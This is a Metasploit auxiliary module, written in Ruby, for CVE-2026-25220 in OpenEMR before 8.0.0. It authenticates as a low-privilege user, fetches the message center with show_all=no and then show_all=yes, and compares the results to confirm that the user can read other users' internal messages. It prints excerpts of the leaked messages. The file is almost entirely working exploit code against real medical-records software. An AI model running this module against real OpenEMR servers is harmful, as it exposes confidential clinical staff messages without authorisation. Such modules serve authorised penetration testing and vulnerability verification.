##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name'           => 'OpenEMR prior to 8.0.0 Message Center Cross-User Disclosure via show_all',
        'Description'    => %q{
          Broken access control / information disclosure (CWE-639) in OpenEMR prior to 8.0.0.
          interface/main/messages/messages.php passes the GET parameter show_all directly to
          getPnotesByUser(); show_all=yes matches assigned_to LIKE '_%' (all users) with no
          admin ACL check on the data fetch (the admin/super check only hides the Show All link).
          Any authenticated user can read every user's internal messages via messages.php?show_all=yes.
        },
        'Author'         => [
          'Rezwanul Haque', # Original vulnerability discovery
          'AMENDER'         # Metasploit module
        ],
        'License'        => MSF_LICENSE,
        'References'     => [
          ['CVE', '2026-25220']
        ],
        'DisclosureDate' => 'Feb 25, 2026',
        'Notes'          => {
          'Stability'   => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'Username for authentication', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'Password for authentication', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default']),
        OptString.new('MARKER', [false, 'Marker string to confirm cross-user disclosure', 'AMNDRLEAKx7'])
      ]
    )
  end

  def run
    cookies = do_login
    return if cookies.nil?

    # Fetch messages without show_all (baseline - own messages only)
    print_status('Fetching messages without show_all (baseline)...')
    res_own = send_request_cgi(
      'method'   => 'GET',
      'uri'      => normalize_uri(target_uri.path, 'interface', 'main', 'messages', 'messages.php'),
      'cookie'   => cookies,
      'vars_get' => {
        'show_all' => 'no',
        'site'     => datastore['SITE']
      }
    )

    unless res_own
      print_error('Failed to fetch baseline messages - no response.')
      return
    end

    if res_own.body.to_s.include?('Site ID is missing') || res_own.body.to_s.include?('login_screen.php')
      print_error('Session invalid or site missing from baseline request.')
      return
    end

    # Fetch messages with show_all=yes (exploit - all users' messages)
    print_status('Fetching messages with show_all=yes (exploit)...')
    res_all = send_request_cgi(
      'method'   => 'GET',
      'uri'      => normalize_uri(target_uri.path, 'interface', 'main', 'messages', 'messages.php'),
      'cookie'   => cookies,
      'vars_get' => {
        'show_all' => 'yes',
        'site'     => datastore['SITE']
      }
    )

    unless res_all
      print_error('Failed to fetch all messages - no response.')
      return
    end

    if res_all.body.to_s.include?('Site ID is missing') || res_all.body.to_s.include?('login_screen.php')
      print_error('Session invalid or site missing from exploit request.')
      return
    end

    # Differential analysis
    marker = datastore['MARKER']
    in_own = res_own.body.to_s.include?(marker)
    in_all = res_all.body.to_s.include?(marker)

    if in_all && !in_own
      print_good("CVE-2026-25220 CONFIRMED - cross-user message disclosure via show_all=yes")
      print_good("Low-priv user '#{datastore['USERNAME']}' reads another user's message '#{marker}' only under show_all=yes")

      report_vuln(
        host: rhost,
        port: rport,
        name: name,
        refs: references,
        info: "Cross-user message disclosure confirmed with marker: #{marker}"
      )

      # Extract and display some leaked content
      print_status('Leaked messages excerpt:')
      res_all.body.to_s.scan(/#{Regexp.escape(marker)}[^<]{0,100}/).each do |match|
        print_line("  #{match}")
      end
    elsif !in_all && !in_own
      print_error("Not confirmed: marker message '#{marker}' not present (seed missing?).")
    else
      print_error("Not confirmed (no differential): visible in own=#{in_own}, visible in all=#{in_all}")
    end
  end

  def do_login
    # Phase 1: Seed the PHP session via login page
    print_status('Seeding PHP session via login page...')
    res = send_request_cgi(
      'method'   => 'GET',
      'uri'      => normalize_uri(target_uri.path, 'interface', 'login', 'login.php'),
      'vars_get' => {
        'site' => datastore['SITE']
      }
    )

    unless res
      print_error('No response from login page - connection failed.')
      return nil
    end

    cookies = res.get_cookies
    if cookies.to_s.empty?
      print_error('No session cookie received from login page.')
      return nil
    end

    vprint_status("Session cookie obtained: #{cookies[0..60]}...")

    # Phase 2: POST login credentials
    print_status("Authenticating as '#{datastore['USERNAME']}'...")
    res = send_request_cgi(
      'method'    => 'POST',
      'uri'       => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie'    => cookies,
      'vars_get'  => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider'                 => 'Default',
        'authUser'                     => datastore['USERNAME'],
        'clearPass'                    => datastore['PASSWORD'],
        'languageChoice'               => '1'
      }
    )

    unless res
      print_error('No response from login request.')
      return nil
    end

    # Refresh cookies if rotated
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?

    # Check for login failure indicators
    location = res.headers['Location'].to_s
    if location.include?('login_screen.php') || location.include?('error=1')
      print_error('Login failed - invalid credentials or site.')
      return nil
    end

    # Phase 2b: Two-phase login - must follow token_main redirect to finalize session
    unless location.include?('token_main')
      print_error('Login failed - no token_main in redirect (authentication rejected).')
      return nil
    end

    print_status('Following two-phase login redirect (token_main)...')

    # Handle relative vs absolute redirect URL
    if location.start_with?('/')
      redirect_uri = location
    elsif location.start_with?('http')
      redirect_uri = URI.parse(location).request_uri
    else
      redirect_uri = normalize_uri(target_uri.path, 'interface', 'main', location)
    end

    res = send_request_cgi(
      'method' => 'GET',
      'uri'    => redirect_uri,
      'cookie' => cookies
    )

    unless res
      print_error('Failed to complete two-phase login - no response from token redirect.')
      return nil
    end

    # Refresh cookies after finalization
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?

    print_good('Authentication successful.')
    cookies
  end
end
